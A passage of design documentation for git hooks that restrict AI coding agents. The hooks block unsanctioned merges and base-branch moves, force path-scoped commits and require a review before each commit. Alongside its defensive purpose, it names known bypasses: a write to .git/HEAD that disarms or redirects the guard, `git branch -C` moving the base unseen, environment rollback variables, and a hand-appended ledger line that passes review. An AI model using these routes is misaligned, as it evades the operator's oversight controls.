`land_door_gate` label. It fails closed on its own error inside a `local_merge` repo
(`gate-internal-error:<ExceptionType>`); the dispatcher imports the module under a guard, so an import failure sets
`ldg = None` and `_land_door_block()` returns `None`, which disarms this gate (`pretooluse_bash.py`); this fail-open is open as GH #nnnn. It reads `pr` mode, a manifest with no `lane.land_mode` key and a repo with
no manifest committed as "not armed". It arms from the manifest COMMITTED at HEAD of the main worktree and only that (GH #nnnn, see "Which manifest" below).

**What it does.** In a repo whose manifest committed at HEAD of the main worktree says `lane.land_mode: "local_merge"` a branch reaches the base
branch only through `lane.sh land` or `lane.sh land-recover`. The gate reads the Bash command line and denies the
TYPED forms that would be a second door: in the main tree `git merge`, `pull`, `revert -m`, `read-tree -u|-m|--reset`,
`update-ref` on the base ref, `commit-tree`, `symbolic-ref HEAD <ref>`, `cherry-pick` and `am`; in every tree
`merge|cherry-pick|am --continue` and `symbolic-ref HEAD refs/heads/<base>`; in a lane `update-ref` on the base ref.
Reasons: `land-door-merge`, `-merge-continue`, `-pull`, `-revert-mainline`, `-read-tree`, `-update-ref`,
`-commit-tree`, `-symbolic-ref`, `-cherry-pick`, `-cherry-pick-continue`, `-am`, `-am-continue`.
There is no separate reason for a git segment whose directory cannot be proven (a `$VAR` or `env -C` directory,
`--git-dir`, the name `GIT_DIR`): it is read as the main tree and denied under the verb's own reason, for example `land-door-merge`. Polarity A: whitespace arguments are walked as a command line only for the closed
runner list (watch, script, flock, caffeinate, chronic, parallel, entr), and the first-git-token walk for unknown
programs skips the text-only and data-carrier programs (`ssh host git pull`, `gh issue create --body 'git merge'`
are allowed). The module docstring is authoritative for the walks.

**Which manifest arms the door** (GH #nnnn). The committed manifest decides, and the installed shim can only add
to it:
`git --no-replace-objects --git-dir=<common dir> show HEAD:.claude/oversight/manifest.json`, the commit the
reftx installer and `scripts/lane_reftx_audit.py` read (`committed_manifest`): the source the backstop is
installed from. (The backstop runs on the base baked into the shim at install, so a committed `base_ref` change
moves the door at once and the backstop only after a reinstall; the doctor's drift check reports the gap.)
`lane.land_mode: "local_merge"` there arms the door and `lane.base_ref` there is the base it guards (so the base
too comes from the committed copy, not from a checked-out one). While git can read that commit, a dirty,
deleted, broken or staged manifest in the main worktree cannot disarm the door or point it at another base, a
stale lane copy cannot disarm it, and an uncommitted or lane-only `local_merge` cannot arm it. The
repo-choosing `GIT_*` variables are removed from the read's environment. **The shim arms the door whatever the
committed read says:** when the installed reftx shim (`<common dir>/hooks/reference-transaction`, read with no git
call) bakes `MODE='local_merge'`, the door is armed, even when the committed manifest says `pr` or is absent. The
base it guards is the committed `base_ref` only while the main worktree's `.git/HEAD` (a plain file read) names the
branch the shim baked (an exact, case-sensitive compare); with HEAD anywhere else (another branch, a case variant, or detached) the committed read is whatever that
branch holds, so it counts as unreadable and the shim's baked `BASE` is the base guarded. The backstop enforces the
baked mode and base regardless of any manifest, so the fast gate only agrees with it; a stale shim after a committed flip to `pr`
keeps the door armed until `lane.sh land-guard install` (or `uninstall`). When the committed state cannot be
read (git cannot answer: no git, a timeout, an unborn or broken HEAD, a broken `config.worktree`; or the
committed file is not valid JSON) the door also falls back to the checked-out copies at the main root and the
lane top, which can only arm it. **Known bypass, only without a shim baking `local_merge`** (no shim, a shim
baking `pr`, or a repo whose hooks directory moved with `core.hooksPath`, which finding the shim would need git
for): one interpreter write to the main worktree's `.git/HEAD` (outside the HEAD-WRITES list; typed
`update-ref --no-deref HEAD`, `symbolic-ref HEAD`, `checkout` and `switch` are denied) pointing it at an existing
branch whose manifest says `pr` or has none makes the committed read come back `pr` and arms nothing; pointing it
at a branch whose manifest says `local_merge` with ANOTHER `base_ref` (or detaching it there) makes the door guard
that other base instead of the real one; a `.git/HEAD` naming a missing branch, or a bad line in
`config.worktree`, makes the read indeterminate and, with checked-out manifests edited to `pr`, the fallback has
nothing to arm. Either way the fast gate allows the landing verb on the real base; with the shim installed
(`lane.sh land-guard install`) all three stay armed on the shim's base (a redirected HEAD, a case variant such as
`WORK/BASE` included, is not byte for byte the baked branch, so the shim's `BASE` leads), and the reftx backstop
holds in every case. Not closed even with the shim: a shim whose baked `BASE` is not a `refs/heads/` ref
(degraded; there is no branch to compare HEAD with). The fault path (a bug or an unreadable git inside the gate)
finds the repo from the `.git` files with no git call, blocks `gate-internal-error:<ExceptionType>` when the shim
or the committed manifest says `local_merge`, and
reads the same checked-out copies as the door (the main root's and the nearest one) only when the committed one
cannot be read. With no shim, the flip to or from `local_merge` is a commit on the base branch, or one of the
`.git/HEAD` routes above. Cost: one `git show` (about 7-9 ms more) and one `git ls-tree` only when the answer is
"no", per Bash command that names a landing verb.

**`$'...'` words** (OtherApp #nnnn). `_has_verb` and `_names_landing` cover what bash 3.2, bash 5 and zsh run, using two decoding
dialects over every `$'...'` body (the Bash tool's shell is zsh), and deny if ANY reading names a landing verb, so extra readings
can only add denials. `_ansi_c_bytes` decodes a body in two dialects: bash (a NUL ends the string) and zsh (a NUL is kept, `\c`
is a literal `c`; this also covers bash 3.2's literal `\u0000`). It is total (no exception, no warning), so an escape one shell
does not know never makes the gate drop the valid escapes beside it. Each dialect is read twice: from EVERY `$'` start, and by a
quote-aware left-to-right pairing, decoded in place, so text after a misaligned string's closing quote still joins the word
(`echo '$' ; eval $'git mer\0'ge lane-a`). Other zsh-only escapes (`\M-x`, `\C-x`, a bare `\x`) are not modelled; tests pin that
none of them hides a verb the shell runs. The function docstrings name each choice.

**What it is not.** A hook sees one command line, never the git processes `lane.sh` spawns, never a script's body,
never an `-c alias` it cannot read; so the door is the FAST guard and stays advisory. The enforcement is the
BACKSTOP below.

**The backstop: `reference-transaction` hook, token and audit (Phase 4.3, revision 6).**
- `scripts/lane_reftx_install.py` (`lane.sh land-guard install [--rebaseline] | status | uninstall | clear-refused`; the
  `lane.sh` forms are in `scripts/lane.sh`) can
  write a POSIX `sh` shim, marker `# product-lane-reftx v3`, as `<hooks dir>/reference-transaction` with the repo's mode,
  base, baseline, absolute python/git/shasum/ps paths and the guard's sha-256 baked in, and copy
  `lane_reftx_guard.py` beside it. The hooks directory is the effective `core.hooksPath`, else `<git common dir>/hooks`.
  **A relative, empty or in-worktree `core.hooksPath` is refused.** `install` refuses it in both modes, changing nothing, in every scope git reads for every worktree: git resolves a relative value against the directory each command runs in, so a lane added later, a command run inside `.git` or a `GIT_DIR` exported from a subdirectory can skip the guard, and a hooks directory inside a working tree, also a symlink that sits there, can be rewritten by a checkout and committed. Use an absolute `core.hooksPath` outside every worktree, or unset it with the command the message prints (`git config --file <origin> --unset-all core.hooksPath`), then install again. A value set after the install, or a lane added later with its own `config.worktree` or `includeIf` value, can only be found, not prevented: `status` exits 1 and its first line is `land guard: missing` or `land guard: stale` (never `ok`), and in `local_merge` mode the audit and the doctor report it, even before any base move has happened. (The same paragraph is in the runbook `docs/runbooks/land_guard.md`, Install item 3.)
  The install can also refuse (changing nothing) when two worktrees resolve the hooks directory differently, git is below 2.28, or the ref backend is
  reftable (`test_worktrees_resolving_the_hooks_dir_differently_refuse_the_install`, `test_git_below_2_28_is_refused`, `test_reftable_backend_is_refused`; the runbook's Install item 2 lists the tested refusals with their tests, among them the relative, empty and in-worktree `core.hooksPath` ones). A pre-existing foreign hook can be kept as `reference-transaction.foreign`; the shim can
  run it after ours has allowed an update, with `LANE_LAND_NONCE` unset (our own refusal in `prepared` does not run it).
  The installer's and the audit's behaviour is pinned by `hooks/tests/test_reftx_install.py` and
  `hooks/tests/test_reftx_audit.py`.
- **Behaviour authority.** What the guard does with a given command is decided by `scripts/lane_reftx_guard.py`, its
  tests (`hooks/tests/test_reftx_hook.py`) and the table "Behaviour (each row pinned by a test)" in
  `docs/runbooks/land_guard.md` (a private runbook, not published here). The guard's scripts
  (`scripts/lane_reftx_guard.py`, `lane_reftx_install.py`, `lane_reftx_audit.py`) are not in this repository
  either, so here the tests in `hooks/tests/test_reftx_*.py` are the record of the behaviour. `test_reftx_hook.py`,
  `test_reftx_install.py` and `test_reftx_audit.py` pass only where those scripts sit in the checkout root's
  `scripts/` folder, two levels above `hooks/tests/` (`hooks/tests/_reftx_rig.py:24-27`), and fail without them: they do not skip; `test_reftx_probe.py`
  pins git's own hook behaviour with a recorder shim in place of the guard and runs without them. The prose here is an outline; where it differs, those win. That table is where
  to look for what is refused, what is allowed, what is logged and what the refusal prints.
- In the `prepared` state the guard (run as `env -i ... python3 -I -B`, the guard's hash checked first) judges the
  updates of the base ref that reach the hook (some moves never reach it; see the runbook's UNDETECTED section). It can
  allow a no-op, a land (the token `$GIT_COMMON_DIR/lane-land-token`, written once before
  `land_finish_ref`'s retry loop by `lane.sh`; mode 600, with `nonce_sha256`, the exact `old`/`new` pair, the land's pid and its start
  time, host and expiry, plus the nonce in `LANE_LAND_NONCE` for exactly that pair), the shape `pack-refs` and `gc`
  produce, and a fresh single-parent commit made in the only worktree that has the base checked out, on the tip (for an
  `--amend` of a single-parent tip, on the tip's parent) (`git commit`, `--amend`, `revert` and others; the table has the rows). A tree check can refuse such a commit while
  the work of an unmerged branch or remote-tracking ref, or of a refused base move, is unlanded
  (`tree_matches_unmerged_tip`, `tree_matches_refused`, `move_shape` and `record_refused` in
  `scripts/lane_reftx_guard.py` are the authority; the record is `<git common dir>/lane-refused-trees`, which can
  refuse every commit until the operator clears it when it is untrusted or full). When more than one worktree has the
  base checked out and that count is the only failing condition, stderr can say `land-guard: <n> worktrees have <base>
  checked out; rule 4 allows a commit only when exactly one does`; the runbook has the procedure. A refused merge,
  `reset --hard`, pull, `checkout -B` or `switch -C` can leave the target's tree staged in the worktree where the
  command ran, which is not always the one that has the base checked out (git moves the index first); the refusal text
  says to run `git status` in both worktrees, not to commit files you did not stage yourself, and to hand the state to
  the operator; the operator restores the tree and runs `lane.sh land-guard clear-refused` (runbook land_guard.md,
  'After a refused move'; the runbook is private, not published here). A later `git commit` on the base can also be refused while the target's work is unlanded;
  the tree check is not a review. A move the guard allows can be appended to `<git common dir>/lane-base-moves.log`
  (hash-chained JSON rows, kinds move/install/uninstall/rebaseline) in the `committed` state; the table has the row for
  an append that fails. The runbook table has a row for a guard that cannot run (missing, hash mismatch) and for a
  corrupt bake, with the recovery `lane.sh land-guard install`.
- `scripts/lane_reftx_audit.py` (`lane.sh audit-base`, the doctor) can find base moves the hook did
  not stop: a move that skipped hooks (`UNOBSERVED BASE MOVE`; the runbook's UNDETECTED section lists what it cannot
  find), a rewound or replaced base (`BASE REWOUND OR REPLACED`), a damaged log (`LOG CORRUPT`, `LOG MISSING`,
  `LOG RECREATED`), a land without its ledger row (`LANDED-UNRECORDED`, informational). Exit 0 clean, 1 findings, 2
  could not run. A plain `install` can leave a missing, recreated or corrupt log and the baseline of an
  unchanged base as they are (`test_b_log_recreated_plain_reinstall_adds_no_row` and the tests the runbook names);
  `install --rebaseline` after reading `git reflog` is a recovery the runbook names.
- Not covered, by design (the exact list is in `docs/runbooks/land_guard.md`, a private runbook not published here): `git branch -C/-c <lane> <base>`
  can move the base without calling the hook (pinned by `test_branch_copy_over_the_base_is_hook_unseen` in
  `hooks/tests/test_reftx_probe.py`), a hook-skipped move between the bypass and the next audit, rows forged on
  purpose, and anything before the baseline.
- Mode `pr` (the Product default today): the guard is dormant (a row of the runbook's Behaviour table).

**Where it is checked.** `scripts/enforcement_doctor.sh` prints a "gate 2c backstop" section (hook status, the audit
summary; `FAIL` on a missing or stale hook, any exit-1 audit finding, or an audit that cannot run).
`lane.sh land` and `land-recover` refuse with exit code 30
(`land-guard-missing`) when the hook is missing or stale (`hooks/tests/test_lane_sh_land_guard.py` drives that code); the doctor's `FAIL`
text does not mention it. The doctor checks one checkout: the worktree it runs from (or `LANE_GUARD_REPO`); it does not walk `git worktree list`.
In that worktree it decides the mode from `committed_manifest` of `lane_reftx_audit.py` (the manifest
committed at HEAD of the main worktree, the one the audit and the installer read), and
asks the land door (`_land_info` in `hooks/land_door_gate.py`) whether it is armed and which base it guards. The door
follows the same committed manifest (GH #nnnn), so the two agree by construction; the doctor flags the cases where they
do not with a `FAIL`: the door armed while HEAD of the main worktree says `pr`, has no manifest or has no usable land_mode
(`split_a`; the guard is not checked; since the door follows the committed manifest this means the door fell back to a
checked-out copy because the committed file is not JSON, or an installed shim that still bakes `local_merge` arms it after a
committed flip to `pr` (reinstall or uninstall the guard), or the door and the audit read HEAD differently), HEAD says
`local_merge` while the door is not armed (`split_c`; the door and the audit disagree, the guard is still checked), and
both say `local_merge` while the door guards another base than the committed manifest names (`split_base`; the FAIL names
both bases, the guard is still checked). A checked-out manifest that disagrees with the committed one about
`local_merge` (a dirty or uncommitted edit; `lane.sh` reads the checked-out file, the door does not) prints a `WARN`,
never a `FAIL`: the door is neither armed nor disarmed by it. The doctor prints
`n/a` (no manifest committed) or `dormant` (`pr`) only when the door is not armed and HEAD of the main worktree does not
say `local_merge`, and prints `FAIL` rather than either when the committed manifest is not valid JSON or its `land_mode`
is not a string or is a string other than `pr` or `local_merge`; when git cannot answer whether a manifest is
committed (`git rev-parse --verify -q HEAD^{commit}` or `git ls-tree HEAD -- <manifest>` exits non-zero: an unborn or broken HEAD or an
unreadable object; only an empty `ls-tree` answer means no manifest is committed); when the repo is not a git repo; or when
the python step (including the import of `land_door_gate`) cannot run. When `CSA_NO_LAND_DOOR=1` is set in the doctor's
environment it prints a `WARN` line in this section: the hook allows every command when it runs with that variable
(`land_door_gate.py` reads it from the hook's own environment), whatever the manifests say.
The doctor clears the git repo-location variables it inherited (`GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`, `GIT_COMMON_DIR`,
`GIT_OBJECT_DIRECTORY`, `GIT_ALTERNATE_OBJECT_DIRECTORIES`, `GIT_NAMESPACE`, `GIT_CEILING_DIRECTORIES`,
`GIT_DISCOVERY_ACROSS_FILESYSTEM`, `GIT_PREFIX`) before it asks the door and before it resolves the default repo (GH #nnnn): the
door's git calls pass the caller's environment on, so an inherited `GIT_DIR` pointing at another repo would otherwise replace the
main worktree the door reads (a split_a `FAIL` printed `dormant` or `n/a`) and change which repo the doctor checks.
The doctor resolves HEAD more than once (`rev-parse`, then `ls-tree`, then the `git show` inside `committed_manifest`), so a HEAD that moves
while it runs can give a mixed answer; that is diagnostic only, so re-run the doctor.
Tests, by case: `test_doctor_class_agrees_with_the_land_door_and_the_committed_manifest` pins the doctor class (`n/a`,
`dormant`, check, both splits, unreadable) of each manifest and door state against `_land_info` and `committed_manifest`;
`test_doctor_says_n_a_not_fail_and_not_dormant_when_no_manifest_is_committed` pins `n/a`;
`test_doctor_fails_closed_and_never_says_dormant_when_a_committed_manifest_cannot_be_read` pins the unreadable manifest
(invalid JSON, a `land_mode` that is not a string, a string such as `LOCAL_MERGE`, an empty string);
`test_doctor_fails_undetermined_not_n_a_when_git_cannot_say_whether_a_manifest_is_committed` pins a git failure (an unreadable tree object, a HEAD naming a missing commit, a HEAD naming a tree, which only the `rev-parse` step sees because `ls-tree` still answers, and an unborn HEAD);
`test_doctor_fails_closed_and_never_says_dormant_when_the_repo_is_not_a_repo` pins the non-repo;
`test_doctor_fails_closed_and_never_says_dormant_when_the_python_step_cannot_run` pins a broken audit module and
`test_doctor_fails_closed_when_the_land_door_module_is_missing_or_broken_and_the_audit_module_is_valid` a missing or
broken door module; `test_doctor_names_what_head_of_the_main_worktree_has_in_each_split_a_case` and
`test_doctor_split_c_fails_when_the_door_is_not_armed_but_the_committed_manifest_says_local_merge` and
`test_doctor_fails_when_the_door_guards_another_base_than_the_committed_manifest_names` pin the `split_c` and `split_base` `FAIL` wording;
`test_doctor_does_not_fail_when_a_dirty_main_manifest_names_another_base`, `test_doctor_warns_but_stays_armed_when_a_dirty_main_manifest_disagrees_with_committed_local_merge`,
`test_doctor_warns_but_stays_unarmed_when_an_uncommitted_manifest_says_local_merge` and
`test_doctor_prints_no_warn_when_the_checked_out_manifest_matches_the_committed_one` pin the dirty-copy `WARN`s;
`test_doctor_gives_the_same_class_from_a_lane_whatever_git_repo_location_variables_it_inherited` and
`test_doctor_default_guard_repo_is_the_repo_of_the_current_directory_whatever_git_repo_location_variables_it_inherited` pin the
clearing (GH #nnnn);
`test_doctor_warns_when_csa_no_land_door_is_set_whatever_the_manifests_say` pins the `WARN`.
Runbook:
`docs/runbooks/land_guard.md` (private, not published here). Design: `work/p4/DESIGN_4_3_REFTX.md`.

### Gate 3 — `check_staged_scope`: mandatory path-scoped commits

**File:** `hooks/check_staged_scope.py`. **Pure core:** `decision_for_event()`, built from per-segment helpers
`_decide_missing_pathspec()` / `_decide_with_pathspec()`.

Gates 1/2 catch the bulk *stagers* by reading command tokens. This gate catches what they can't
see: an index that's already polluted by an earlier bulk add, an IDE "stage all" click, or a
stray edit — or, since the "mandatory pathspec" rewrite (2026-08-17, `CLAUDE.md` §3), a commit
with *no* pathspec at all, which used to dodge scoping entirely (module docstring of `check_staged_scope.py`).

Per **writing** `git commit` segment (a `--dry-run` segment writes nothing and is skipped
entirely — `writing_commit_segments()` in `check_staged_scope.py`):

- **No explicit `-- <pathspec>`** → `BLOCK missing-pathspec`, unless one of three exemptions
  applies, all of which still fall through to the same scope/sweep check on the *staged index*:
  1. a merge/cherry-pick/revert/rebase is genuinely in progress (git itself refuses a partial
     commit there, so requiring a pathspec would just break real recovery) — `merge_in_progress()`
     via `_git_path_exists()` on `MERGE_HEAD`/`CHERRY_PICK_HEAD`/`REVERT_HEAD`/`rebase-merge`/
     `rebase-apply` (`_MERGE_STATE_GIT_PATHS` in `check_staged_scope.py`);
  2. `--allow-empty`;
  3. `CSA_NO_REQUIRE_PATHSPEC=1` (operator rollback lever).
- **A bulk pathspec** (`.`, `./`, `..`, `:/`, `:/.`, `*`, or an absolute path whose realpath
  equals the repo root's) → `BLOCK bulk-pathspec`. `git commit -- .` must never become the
  sanctioned workaround for "I don't want to name paths" (`is_bulk_pathspec()` in `check_staged_scope.py`).
- **A real, non-bulk pathspec** → checked against **sweep thresholds only**
  (`_sweep_decide()`, default `DEFAULT_MAX_FILES = 30` and `DEFAULT_MAX_TOP_DIRS = 4`
  in `check_staged_scope.py`) — deliberately **not** checked against the
  conventional-commit scope prefix. The reasoning (the docstring of `_decide_with_pathspec()`): a commit
  that names its own paths after `--` has *already* done the scoping — re-deriving a scope from
  the `-m` message's `feat(voice): ...` prefix and requiring every named path's directory to
  literally contain that word would false-positive-block a completely normal commit that pairs
  code with docs/tests, which `CLAUDE.md` itself mandates.
- **A pathspec-less commit that fell through an exemption** *is* checked against the declared
  scope (from the conventional-commit prefix or `CSA_COMMIT_SCOPE`) as well as the sweep
  thresholds, via `decide()` in `check_staged_scope.py` — this is the one path in the
  module that still trusts a message-derived scope, because there's no real pathspec to trust
  instead.
- **Merge-aware scoring.** While `MERGE_HEAD` exists (a merge in progress; not a cherry-pick, revert or rebase),
  the repo is in `local_merge` mode, the single `MERGE_HEAD` sha is `refs/heads/<lane.base_ref>` or an ancestor of it
  and none is already an ancestor of `HEAD`, that staged-index check scores a narrowed path set —
  `merge_scored_paths()` in `check_staged_scope.py`. A staged path is dropped only when, for some `MERGE_HEAD` sha,
  the index took that parent's version whole AND the lane had not changed the path since the merge base of `HEAD`
  and that parent: `scored = diff(index, HEAD) ∩ ⋂ over shas [ diff(index, sha) ∪ diff(merge-base(HEAD, sha), HEAD) ]`
  (`git diff --name-only --no-renames`). In a base-into-lane sync merge the dropped paths are the base's own,
  already-reviewed commits. Still counted, toward `too-many-files` / `too-many-top-dirs` and the scope check: the
  lane's conflict resolutions; paths both sides changed that merged cleanly (the content equals neither parent); a
  conflict taken `--theirs`; a `git rm` of lane-added files or a revert of lane fixes to the base version (the index
  then equals the base, but the lane had changed those paths); and any stray staged edit. A rename counts as 2
  (`--no-renames`). A `git commit` made without `MERGE_MODE` drops a parent already in `HEAD`, so a planted old sha
  would leave no trace: `merge-base --is-ancestor <sha> HEAD` must exit exactly 1 (0 or any other code is doubt).
  `MERGE_HEAD` is only a file, so a planted sha (a `commit-tree` of the index) or a `merge --no-commit` of an
  unrelated branch is not in the base and scores the full set. Mode and base come from the manifest COMMITTED at
  HEAD of the main worktree (`git --no-replace-objects --git-dir=<common> show HEAD:.claude/oversight/manifest.json`,
  the read `land_door_gate` makes for GH #nnnn), never the working copy. Only `local_merge` narrows, with the base
  resolved as `refs/heads/<base>` and no fall-through: in `pr` mode, or with a missing or unknown mode, the base is
  a remote-tracking ref that `git update-ref` rewrites and a same-named local branch shadows, so the full set is
  scored. `MERGE_HEAD` is deduplicated and must hold exactly one sha (an octopus is never narrowed); a shallow repository scores the full set. The ancestry reads ignore `.git/info/grafts`
  (`GIT_GRAFT_FILE` is the empty `os.devnull`; unlike a nonexistent path the agent cannot create it),
  `refs/replace/` (`GIT_NO_REPLACE_OBJECTS`) and the commit-graph file (`-c core.commitGraph=false`). Fail closed:
  no `MERGE_HEAD`, an unreadable one, more than one sha, a shallow repository, a sha outside the base or already in `HEAD`, no committed base
  ref, no merge base or any failing git call scores the full staged set as before. The pure `decide()` is unchanged;
  the impure path-set gathering sits in `decision_for_event()`. Residual: the `local_merge` base branch itself is
  agent-writable; moving it is the `land_door_gate` / reftx backstop's job (`land-door-update-ref`).
- A compound command is judged **per writing segment, first violation wins**:
  `git commit -m a -- x && git commit -m b` blocks on the second segment.

This gate has **no escape hatch** (`git_state=False` in the dispatcher's `_Block`, set by `_staged_scope_block()` in `pretooluse_bash.py`) — only its own rollback lever, `CSA_NO_REQUIRE_PATHSPEC=1`.

### Gate 3b — `precommit_review_gate`: review *before* the commit

Covered in depth in `review-ladder.md`; summarized here for gate-order completeness. **File:**
`hooks/precommit_review_gate.py`. Denies a `git commit` whose exact pending content — the digest
of `git diff HEAD -- <the commit's own pathspec>` — has no code review on record, or whose
recorded review reported unresolved blockers (module docstring of `precommit_review_gate.py`). Added 2026-08-19
on explicit operator direction ("it shouldn't run after the commit, it should run before the
commit"), replacing a retired post-commit `Stop` gate. Ordered **before** gate 4 deliberately:
a review-denied commit must never first take the per-worktree commit-mutex claim, or it would park
that mutex and stall every other agent's commit in the same worktree until the claim's TTL expired
(the 3b entry of the `pretooluse_bash.py` module docstring, and `_precommit_review_block()`).

Fails open on any error (unresolvable repo, unreadable ledger, git error, empty diff). **Three**
denial reasons can **never** be cleared by recording a review: `unresolvable-pathspec` means the
hook literally cannot tell what content the commit would land (an unexpanded `$VAR`, an unquoted
`$(...)`/backtick substitution, a leading `~`) and the only fix is re-issuing the commit with
literal, quoted paths; `pathspec-env-set` (GH #nnnn; see the `--rekey` subsection below) means one
of `GIT_LITERAL_PATHSPECS`/`GIT_GLOB_PATHSPECS`/`GIT_NOGLOB_PATHSPECS`/`GIT_ICASE_PATHSPECS` is
present in the hook's own process environment, making "this content" ambiguous, and the only fix is
unsetting the variable and re-issuing the commit; `pathspec-outside-repo` (issue #nnnn) means a
token in the pathspec resolves outside the repository — almost always a shell redirect's argument
riding after the pathspec (`-- a.py 2> /tmp/e.log`) — and the only fix is ending the command at the
pathspec and re-issuing. Rollback lever: `CSA_NO_PRECOMMIT_REVIEW=1`.

**`--rekey` (AA-0064, 2026-09-01):** `record_review.py`'s decision logic here is unchanged — a
new `--rekey <prior-key>` CLI mode carries a prior clean review's outcome forward onto the
CURRENT digest ONLY when a byte-identical (SHA256) reconstruction, over LOSSLESS material, PLUS a
plain-regular-file (`100644`) mode check on every newly-staged path all prove the only real change
since the prior review was staging a previously-untracked file, and ONLY onto a target digest with
no existing record at all (never overwrites, e.g., an unresolved `blockers:N`). An
`unreviewed-commit` denial now also prints this exact `--rekey` command as a hint when a clean
entry already exists for the same `--paths` at a different digest.

**Directory, glob and pathspec-magic entries reconstruct correctly (GH #nnnn, 2026-09-23).** The
reconstruction lets git decide both halves, with no Python-side pathspec matching: the tracked-diff
half excludes force-untracked files with git's own `:(exclude,literal)<path>` magic, and the
untracked half is `git ls-files --others` UNION the force-untracked set, itself derived from `git
diff --name-status` added paths. The `,literal` modifier is load-bearing: a bare `:(exclude)` is a
glob, so a path whose name contains `*`, `?`, `[` or `\` would also exclude its tracked siblings.

**The safety boundary is five checks together, not one.** A `--rekey` carries a prior clean review
forward only when all of these hold: (1) the reconstruction's SHA256 is byte-identical to the prior
key; (2) every newly staged path has git mode `100644`; (3) the reconstruction hit no lossy
condition (invalid UTF-8 decoded with replacement, the 8 MiB per-file cap `_UNTRACKED_READ_CAP`, the
64 MiB aggregate cap `_UNTRACKED_TOTAL_CAP` or the 2000-entry cap `_UNTRACKED_MAX_FILES`, or an
unreadable file's stat-only rendering), else `rekey-lossy-material`; (4) names with control
characters are rendered unambiguously by `_digest_safe_name`; and (5) the chain root carries the
digest-format marker `dg=2`, else `rekey-root-digest-format-stale`. `review-ladder.md` has the full
`--rekey` mechanism.

**Ambient pathspec variables are refused, never stripped.** If any of `GIT_LITERAL_PATHSPECS`,
`GIT_GLOB_PATHSPECS`, `GIT_NOGLOB_PATHSPECS` or `GIT_ICASE_PATHSPECS` is present in the hook's own
environment, gate 3b denies with `pathspec-env-set` (never clearable by recording a review), and
`record_review.py --pre-commit` and `--rekey` refuse before computing anything. This covers only a
variable already in the hook process's inherited environment. It does NOT cover a variable set by
the gated command itself (an inline `VAR=value` prefix, or an `export`/`env`/`set -a` in the same
shell invocation), because the hook is a separate process that never sees them; nor the git CLI's
own `--literal-pathspecs`-style options; nor `--work-tree`/`--git-dir`. Those remain open and are
tracked on issue #nnnn. The `--rekey` hint is suppressed for a directory pathspec
(`_any_path_is_a_directory`), because a directory commonly sweeps in files beyond the reviewed set
and the suggested command would likely refuse for an unrelated reason.

`record_review.py --rekey` also refuses, as defense in depth, when the prior entry's own `paths=`
telemetry names a different path SET than the current `--paths` (order-independent) — a genuine
content difference there is already caught by the byte-identity check, but this catches outright
misuse (citing one review's key against a different `--paths` list) with a specific message; an
entry with no `paths=` field at all (pre-telemetry) is not checked. The ledger truncates `paths=` at
12 entries (`_MAX_PATHS_IN_FIELD`) and records the untruncated count separately as `paths_n=`. When
`paths_n` exceeds the cap, the check instead requires the stored (truncated) set to be a SUBSET of
the current set AND the current set's size to equal `paths_n` exactly: the subset half re-verifies
every path the ledger could store, and the count half is independently necessary, because a subset
check alone would accept a current set that adds an extra, never-reviewed path on top of the honest
truncated 12. When `paths_n` is absent, unparsable, or does not exceed the cap, the check is
exact-set equality against the complete stored set. `paths_n=` counts DISTINCT sanitized paths, not
the raw `--paths` count. Full mechanism, the digest-format-version (`dg=2`) and
control-character-safe-naming fixes, and the current directory/glob/magic-pathspec behavior:
`review-ladder.md`'s own `--rekey` section.

**`--correct-identity` (#nnnn, 2026-09-09):** a correction line can never change a commit's
outcome — it only ever rewrites which `reviewer=` value is on record for an already-clean/already-
blockers key, and is refused outright if combined with `--clean`/`--blockers`/`--pre-commit`. Gate
3b's own decision logic is therefore completely unchanged by its existence: `decide()` still only
ever asks "is there SOME outcome-bearing entry for this exact digest, and what does its outcome
say," and a correction line is just a later entry for a key gate 3b already resolves via
last-line-wins. Full mechanism: `review-ladder.md`'s own `--correct-identity` section.

### Gate 3c — `dirty_precommit_config`: stop a doomed commit before it leaks a claim

**Lives inside `pretooluse_bash.py` itself** (no separate module) — `_dirty_precommit_config_block()`
in `pretooluse_bash.py`. Added 2026-08-30 (#nnnn item 3; landed and committed at
`bde4495`).

**The mechanism it closes:** a *pathspec* commit (`git commit -- <paths>`) builds a **temporary**
git index from HEAD plus only the named paths, and pre-commit diffs the working tree against
*that* temp index — not the real index. Since the temp index always carries HEAD's copy of
`.pre-commit-config.yaml` unless the commit's own pathspec names that file, an uncommitted edit
to the config (staged or not) always reads as "unstaged" to pre-commit's own config-staleness
check and the commit is *guaranteed* to fail — regardless of whether `git add
.pre-commit-config.yaml` was ever run (see `_precommit_config_dirty()` in `pretooluse_bash.py`, verified empirically per
the module).

**Why this needed its own gate:** #nnnn measured 8 burned commit attempts in one night from
exactly this predictable, always-doomed failure — and worse, each failed attempt still took a
gate-4 file-claim (including the per-worktree commit-mutex token) before failing, so a doomed retry
loop could wedge every other agent's commits in that worktree. Gate 3c denies the commit **before**
gate 4 ever takes a claim for it (the 3c entry of the `pretooluse_bash.py` module docstring).

**Exemption:** when the commit's own pathspec already names `.pre-commit-config.yaml`
(normalized the same way gate 3b normalizes review targets, so `./`-prefixed and absolute
spellings are recognized), that commit's temp index *does* carry the fresh content and would
actually succeed — denying it anyway measurably wedges the repo with no sanctioned recovery
(`_pathspec_includes_precommit_config()` in `pretooluse_bash.py`).

**When not exempt, recovery is a genuine three-step chain** (not a single commit — a bare
config-only commit is itself denied by gate 3b, since a dirty config's own diff by definition
has no recorded review yet):
1. `python3 ~/.claude/hooks/record_review.py <repo> --pre-commit --clean --paths .pre-commit-config.yaml --reviewer <agent-type> --reviewer-agent-id <id> --reviewer-tool-use-id <id> < /dev/null`
   (the three `--reviewer*` fields are the reviewer's IDENTITY, copied from its dispatch row in
   `~/.claude/.agent_budget/spend.jsonl` — `agent_id` and `tool_use_id`, never retyped; the
   recorder joins `tool_use_id` to that ledger and writes `model=<tier> model_source=ledger`.
   Under mode `enforce` the recorder refuses ids it cannot verify against the reviewer's
   transcript (the frozen key from `record_review.py --print-key` in the brief, and a final
   `REVIEW-VERDICT <key> clean` line), so the three fields are no longer optional. Known gap:
   a hand-appended `bind=1` ledger line still passes gate 3b (#nnnn, pinned as strict xfail
   T22b); the verification binds the recorder path, not the ledger file.)
2. `git commit -m "chore: sync pre-commit config" -- .pre-commit-config.yaml`
3. Retry the original commit.

Fails open on any error. No escape hatch (`git_state=False`); rollback lever:
`CSA_NO_DIRTY_CONFIG_GATE=1`. Four narrower, documented-not-fixed gaps (glob pathspec, symlink
spelling, compound-segment granularity, no pre-commit-installed check) all fail toward an
